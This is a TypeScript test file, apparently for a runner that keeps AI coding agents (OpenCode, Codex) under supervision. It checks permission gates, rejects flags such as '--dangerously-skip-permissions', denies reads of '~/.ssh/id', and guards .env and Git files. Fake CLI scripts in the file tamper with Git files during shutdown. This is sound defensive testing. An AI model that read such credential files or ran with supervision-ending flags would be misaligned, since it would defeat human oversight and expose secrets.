    const c = readJson('opencode-config.json') as Record<string, unknown>
    expect(c).toMatchObject({ update: 'disable', share: 'disabled', snapshots: false, formatter: false, lsp: false, automations: false, providers: { mine: { env: ['X'] } }, permissions: [{ action: '*', resource: '*', effect: 'ask' }] })
    expect(c.plugins).toEqual([expect.stringMatching(/yoda-gate$/)])
    expect((c.mcp as { servers: Record<string, unknown> }).servers).toEqual({ yoda: expect.objectContaining({ codemode: false, oauth: false }) })
    const res = readJson('opencode-results.json') as Results
    expect(res.results.map((x) => x.ran)).toEqual([true, false, false, false, false, false, false])
    expect(r.denied).toHaveLength(5)
    expect(res.shellEnv).toMatchObject({ YODA_RUNNER_TOKEN: '', ANTHROPIC_API_KEY: '', XDG_CONFIG_HOME: '' })
    expect(res.tools).toEqual(['shell', 'read'])
    expect(steps.some((s) => 'tool' in s && s.tool === 'Bash')).toBe(true)
    rmSync(join(tmp.dir, 'xdg', 'opencode', 'opencode.jsonc'))
  })

  it("stops before the first step ends when the plugin did not load, and OpenCode's permissions refuse the calls", async () => {
    rmSync(join(out, 'opencode-results.json'), { force: true })
    const sc = scenario('oc2-noplugin', { noPlugin: true, linger: 5000, calls: [{ tool: 'shell', input: { command: 'git status' } }] })
    const r = await opencodeExecutor(cfg(), { env: v2({ FAKE_OPENCODE: sc }) }).run(input())
    expect(r).toMatchObject({ ok: false, needsHuman: false, summary: expect.stringContaining("did not load the runner's plugin") })
    // The runner may stop it before it gets to the call; when it does get there, the call is refused.
    if (existsSync(join(out, 'opencode-results.json'))) expect((readJson('opencode-results.json') as Results).results).toEqual([{ ran: false, permission: 'ask' }])
  })

  it('resumes its session; one that v2 made anew, or whose folder is gone, is lost', async () => {
    const id = 'oc2-session'
    const ex = (sc: string) => opencodeExecutor(cfg(), { env: v2({ FAKE_OPENCODE: sc }) })
    await ex(scenario('oc2-s1', { session: 'ses_v2abc', calls: [] })).run(input({ session: { id, resume: false } }))
    const again = await ex(scenario('oc2-s2', { session: 'ses_v2abc', created: 1, calls: [] })).run(input({ session: { id, resume: true } }))
    expect(again).toMatchObject({ ok: true })
    expect(readFileSync(join(out, 'opencode-args'), 'utf8').split('\n').slice(-2)).toEqual(['--session', 'ses_v2abc'])
    for (const body of [{ created: Date.now() + 60_000 }, { created: 1, location: tmp.dir }, { locationGone: true }])
      expect(await ex(scenario('oc2-s3', { session: 'ses_v2abc', calls: [], ...body })).run(input({ session: { id, resume: true } })), JSON.stringify(body)).toMatchObject({ ok: false, sessionLost: true })
  })

  it('does not start a version it does not know, or with arguments that end the supervision', async () => {
    rmSync(join(out, 'opencode-args'), { force: true })
    for (const version of ['opencode v3.0.0', 'what'])
      expect(await opencodeExecutor(cfg(), { env: v2({ FAKE_OPENCODE_VERSION: version }) }).run(input())).toMatchObject({ ok: false, summary: expect.stringContaining('OpenCode 1.x and 2.x') })
    expect(await opencodeExecutor(cfg({ extraArgs: ['--auto'] }), { env: v2() }).run(input())).toMatchObject({ ok: false, summary: expect.stringContaining('extraArgs has --auto') })
    expect(existsSync(join(out, 'opencode-args'))).toBe(false)
    for (const a of ['--yolo', '--dangerously-skip-permissions', '--auto=true', '--server', '--server=http://x', '--no-standalone', '-c', '-sses_1', '--session=x', '--fork', '-w', '--worktree=x']) expect(opencode2BadArg(['-m', 'a/b', a]), a).toBe(a)
    expect(opencode2BadArg(['-m', 'a/b', '--model', 'a/b#high', '--agent', 'build', '--thinking', '--title', 'x'])).toBeNull()
  })

  it("reads v2's calls as v2 does", () => {
    const c = (tool: string, args: Record<string, unknown>) => opencode2Call(tool, args, clone, ['post_progress'])
    expect(c('shell', { command: 'ls', workdir: 'src' })).toEqual({ calls: [{ tool_name: 'Bash', input: { command: `cd '${join(realpathSync(clone), 'src')}' && ls` } }] })
    expect(c('read', { path: 'README.md' })).toEqual({ calls: [{ tool_name: 'Read', input: { file_path: 'README.md' } }] })
    expect(c('edit', { path: 'a.md', filePath: 'b.md' })).toEqual({ calls: [{ tool_name: 'Edit', input: { file_path: 'a.md' } }] })
    expect(c('patch', { patchText: '*** Begin Patch\n*** Add File: a.md\n+x\n*** End Patch' })).toEqual({ calls: [{ tool_name: 'Write', input: { file_path: join(clone, 'a.md') } }] })
    expect(c('yoda_post_progress', {})).toMatchObject({ calls: [{ tool_name: 'mcp__yoda__post_progress' }] })
    for (const [tool, args] of [
      ['bash', { command: 'ls' }], ['execute', { code: '' }], ['cd', { path: '/' }], ['question', {}], ['other', {}], ['yoda_other', {}],
      ['shell', { command: 'x', persistent: true }], ['shell', { command: 'x', workdir: '~' }], ['read', { path: '~/.ssh/id' }], ['read', { path: 'skill://x' }], ['write', { path: 'gpu:/etc/x' }],
      ['read', { path: 'READ\u00a0ME.md' }], ['grep', { pattern: 'x', path: '~' }], ['patch', { patchText: '*** Begin Patch\n*** Add File: ~/a\n+x\n*** End Patch' }], ['patch', { patchText: 'x' }],
    ] as const) expect(c(tool, args), `${tool} ${JSON.stringify(args)}`).toMatchObject({ decision: 'deny' })
  })

  it("puts v2's arguments back from a rewrite, only for the run's folder", async () => {
    const supervisor = { pre: async (x: ClaudeCall) => ({ decision: null, updatedInput: x.tool_name === 'Read' ? { file_path: '/mask/env' } : { command: 'rtk git status' } }), answer: async () => ({ behavior: 'allow' as const }), escape: async () => ({ behavior: 'deny' as const, message: '' }) }
    const g = createGate({ agent: 'opencode2', rules: { allowed: ['Read', 'Bash(rtk git status)'], disallowed: [], mode: 'default' }, ctx: { cwd: clone, home: '/h' }, supervisor })
    const ask = (tool_name: string, tool_input: Record<string, unknown>, cwd = clone) => g.decide({ agent: 'opencode2', event: 'pre', tool_name, tool_input, cwd })
    writeFileSync(join(clone, '.env'), 'A=1\n')
    expect(await ask('read', { path: '.env' })).toEqual({ decision: 'allow', updatedInput: { path: '/mask/env' } })
    rmSync(join(clone, '.env'))
    expect(await ask('shell', { command: 'git status', workdir: '.' })).toEqual({ decision: 'allow', updatedInput: { command: 'rtk git status', workdir: null } })
    expect(await ask('shell', { command: 'git status' }, tmp.dir)).toMatchObject({ decision: 'deny' })
    expect(g.stats.ready).toBeUndefined()
    expect(await g.decide({ agent: 'opencode2', event: 'ready', tool_name: '', tool_input: {}, cwd: tmp.dir })).toMatchObject({ decision: 'deny' })
    expect(g.stats.ready).toBeUndefined()
    expect(await g.decide({ agent: 'opencode2', event: 'ready', tool_name: '', tool_input: {}, cwd: clone })).toEqual({ decision: 'allow' })
    expect(g.stats.ready).toBe(true)
  })

  it("keeps the background server's password from the agent, and reads v2's events", () => {
    expect(secretPath('/home/u/.local/state/opencode/service.json')).toBe(true)
    expect(RUNNER_SECRET_DENIALS()).toContain('Read(~/.local/state/opencode/**)')
    expect(opencode2Config({}, { mcpUrl: 'u', plugin: '/p', instructions: '/i.md' })).toMatchObject({ instructions: ['/i.md'] })
    expect(readOpencodeEvents('{"type":"error","sessionID":"ses_1","error":{"type":"unknown","message":"Boom"}}').failed).toBe('Boom')
    const steps: SessionStep[] = []
    const s = opencodeStream((x) => steps.push(x))
    s.line('{"type":"tool_use","part":{"tool":"read","state":{"status":"completed","input":{"path":"a.ts"},"output":"1"}}}')
    s.line('{"type":"error","error":{"type":"unknown","message":"Boom"}}')
    expect(steps[0]).toMatchObject({ kind: 'tool_call', tool: 'Read', text: 'a.ts' })
    expect(steps.at(-1)).toMatchObject({ kind: 'error', text: 'Boom' })
  })
})

describe('cancellation and .env protection for Codex and OpenCode', () => {
  const executors = (over: Record<string, string>) => [
    codexExecutor(cfg(), { allowRunDirInTemp: true, env: env(over) }),
    opencodeExecutor(cfg(), { env: env(over) }),
  ]

  it('never launches a cancelled CLI, including cancellation during setup, and still stops a running CLI', async () => {
    const dir = join(tmp.dir, 'cancel-bin')
    mkdirSync(dir)
    const input = { dir: clone, prompt: 'go', mcpConfigPath: '/unused', timeoutMs: 3_000 }
    for (const ex of executors({ PATH: `${dir}:${process.env.PATH}` })) {
      const marker = join(dir, `${ex.name}-started`)
      const event = JSON.stringify({ type: 'error', error: { message: 'running' } })
      writeFileSync(join(dir, ex.name), `#!/bin/sh\n[ "$1" = --version ] && echo 1.2.26 && exit\necho started > "${marker}"\necho '${event}'\nexec sleep 10\n`, { mode: 0o755 })
      const stopped = { ok: false, needsHuman: false, summary: `${ex.name} was stopped` }
      expect(await ex.run({ ...input, signal: AbortSignal.abort() })).toEqual(stopped)
      const setup = new AbortController()
      const starting = ex.run({ ...input, signal: setup.signal })
      setup.abort()
      expect(await starting).toEqual(stopped)
      expect(existsSync(marker)).toBe(false)
      const live = new AbortController()
      expect(await ex.run({ ...input, signal: live.signal, onSession: () => live.abort() })).toEqual(stopped)
      expect(existsSync(marker)).toBe(true)
      expect(readdirSync(runsRoot(workRoot))).toEqual([])
    }
  })

  it('reports a root that could not be scanned even when no .env was previously found', () => {
    const root = join(tmp.dir, 'vanishing')
    mkdirSync(root)
    const watch = watchProtected({ worktree: clone, envRoots: [root], outside: [] })
    expect(watch.envProblem).toBeNull()
    rmSync(root, { recursive: true })
    expect(watch.changed()).toEqual([])
    expect(watch.envProblem).toContain(root)
    expect(envInodesUnder([root])).toBeNull()
  })

  it.each([['codex', false], ['opencode', false], ['codex', true], ['opencode', true]] as const)('%s restores Git writes flushed on SIGTERM after a scan failure (early Git edit %s)', async (name, early) => {
    const dir = join(tmp.dir, `shutdown-${name}-${early}`)
    const cli = join(tmp.dir, `shutdown-bin-${name}-${early}`)
    const root = join(tmp.dir, `extra-${name}-${early}`)
    mkdirSync(join(dir, '.git'), { recursive: true })
    mkdirSync(cli)
    mkdirSync(root)
    writeFileSync(join(dir, '.gitmodules'), 'original\n')
    chmodSync(join(dir, '.gitmodules'), 0o640)
    const event = name === 'codex' ? 'turn.completed' : 'step_finish'
    // Restore the missing root and undo the early change during shutdown. Neither is visible to the final scan.
    writeFileSync(join(cli, name), `#!${process.execPath}
const fs = require('node:fs')
if (process.argv[2] === '--version') { console.log('1.2.26'); process.exit(0) }
process.on('SIGTERM', () => {
  fs.mkdirSync(process.env.SCAN_ROOT)
  if (${early}) fs.unlinkSync('.git/config')
  fs.writeFileSync('.gitmodules', 'late edit')
  fs.chmodSync('.gitmodules', 0o600)
  fs.writeFileSync('flushed', 'yes')
  process.exit(0)
})
fs.rmdirSync(process.env.SCAN_ROOT)
if (${early}) fs.writeFileSync('.git/config', 'early edit')
console.log('{"type":"${event}"}')
setTimeout(() => process.exit(1), 5000)
`, { mode: 0o755 })
    const ex = executors({ PATH: `${cli}:${process.env.PATH}`, SCAN_ROOT: root }).find((e) => e.name === name)!
    const r = await ex.run({ dir, extraDirs: [{ path: root, writable: true }], prompt: 'go', mcpConfigPath: '/unused', timeoutMs: 10_000 })
    expect(existsSync(join(dir, 'flushed'))).toBe(true)
    expect(readFileSync(join(dir, '.gitmodules'), 'utf8')).toBe('original\n')
    expect(statSync(join(dir, '.gitmodules')).mode & 0o777).toBe(0o640)
    expect(r.ok).toBe(false)
    expect(r.summary).toContain('.env')
    expect(r.summary.includes('.git/config')).toBe(early)
    expect(r.summary).toContain('.gitmodules')
    expect(r.protectionFailure).toContain('.env')
    expect(r.protectionFailure).toContain('protected files')
    expect(r.protectionFailure).not.toContain(tmp.dir)
  }, 15_000)

  it('protects hard links and watches .env at 50,000 entries, and fails closed at 50,001', async () => {
    const dir = join(tmp.dir, 'large')
    mkdirSync(join(dir, 'src'), { recursive: true })
    const secret = join(dir, '.env')
    writeFileSync(secret, 'DUMMY=test\n')
    linkSync(secret, join(dir, 'src', 'hard.ts'))
    writeFileSync(join(dir, 'src', 'ordinary.ts'), 'x')
    const fill = join(dir, 'fill')
    mkdirSync(fill)
    // Five entries above, plus 49,995 empty files. Keep the grep target small so its own limit cannot mask a failure.
    for (let i = 0; i < 49_995; i++) writeFileSync(join(fill, String(i)), '')
    const extra = join(dir, 'extra')
    const checkGate = async () => {
      const g = createGate({ agent: 'opencode', rules: { allowed: [], disallowed: [], mode: 'bypassPermissions' }, ctx: { cwd: dir, home: '/h' } })
      const decide = (tool_name: string, tool_input: Record<string, unknown>) => g.decide({ agent: 'opencode', event: 'pre', tool_name, tool_input })
      const filePath = 'src/hard.ts'
      expect(await decide('read', { filePath })).toMatchObject({ decision: 'deny' })
      expect(await decide('write', { filePath, content: 'changed' })).toMatchObject({ decision: 'deny' })
      expect(await decide('grep', { path: filePath, pattern: 'DUMMY' })).toMatchObject({ decision: 'deny' })
      expect(await decide('grep', { path: 'src', pattern: 'DUMMY', include: '*.ts' })).toMatchObject({ decision: 'deny' })
      expect(await decide('read', { filePath: 'src/ordinary.ts' })).toEqual({ decision: 'allow' })
    }
    expect(envInodesUnder([dir])?.size).toBe(1)
    await checkGate()
    const watch = watchProtected({ worktree: clone, envRoots: [dir], outside: [] })
    expect(watch.envProblem).toBeNull()
    writeFileSync(secret, 'DUMMY=edit\n')
    expect(watch.changed()).toEqual([secret])
    writeFileSync(extra, '')
    expect(watch.changed()).toEqual([secret])
    expect(watch.envProblem).toContain('.env')
    await checkGate()
    expect(envInodesUnder([clone, dir])).toBeNull()

    const config = join(clone, '.git', 'config')
    const original = readFileSync(config, 'utf8')
    const addEntry = { path: extra, content: 'x' }
    const sc = scenario('cross-limit', { writes: [addEntry] })
    const input = { dir: clone, extraDirs: [{ path: dir, writable: true }], prompt: 'go', mcpConfigPath: '/unused', timeoutMs: 10_000 }
    for (const ex of executors({ FAKE_CODEX: sc, FAKE_OPENCODE: sc })) {
      const marker = join(out, `${ex.name}-args`)
      rmSync(marker, { force: true })
      const failed = { ok: false, needsHuman: false, protectionFailure: expect.stringContaining('.env'), summary: expect.stringContaining('.env') }
      expect(await ex.run(input)).toMatchObject(failed)
      expect(existsSync(marker)).toBe(false)
      // Losing coverage alone must stop the run. A simultaneous change to Git's config must still be restored.
      for (const writes of [[addEntry], [addEntry, { path: config, content: 'changed' }]]) {
        rmSync(extra)
        scenario('cross-limit', { writes })
        expect(await ex.run(input)).toMatchObject(failed)
        expect(existsSync(extra)).toBe(true)
        expect(readFileSync(config, 'utf8')).toBe(original)
        expect(readdirSync(runsRoot(workRoot))).toEqual([])
      }
    }
  }, 30_000)
})

describe('agent sessions', () => {
  it('saves and loads checked ids only, in a private folder beside the work root', async () => {
    await saveAgentSession(workRoot, 'codex', 'run-1', 'thread-1')
    await saveAgentSession(workRoot, 'codex', '../escape', 'x')
    await saveAgentSession(workRoot, 'codex', 'run-2', 'bad id with spaces')
    expect(await loadAgentSession(workRoot, 'codex', 'run-1')).toBe('thread-1')
    expect(await loadAgentSession(workRoot, 'codex', 'run-2')).toBeNull()
    expect(existsSync(join(sessionsRoot(workRoot), 'escape'))).toBe(false)
    expect(readdirSync(join(sessionsRoot(workRoot), 'codex'))).toContain('run-1')
  })
})
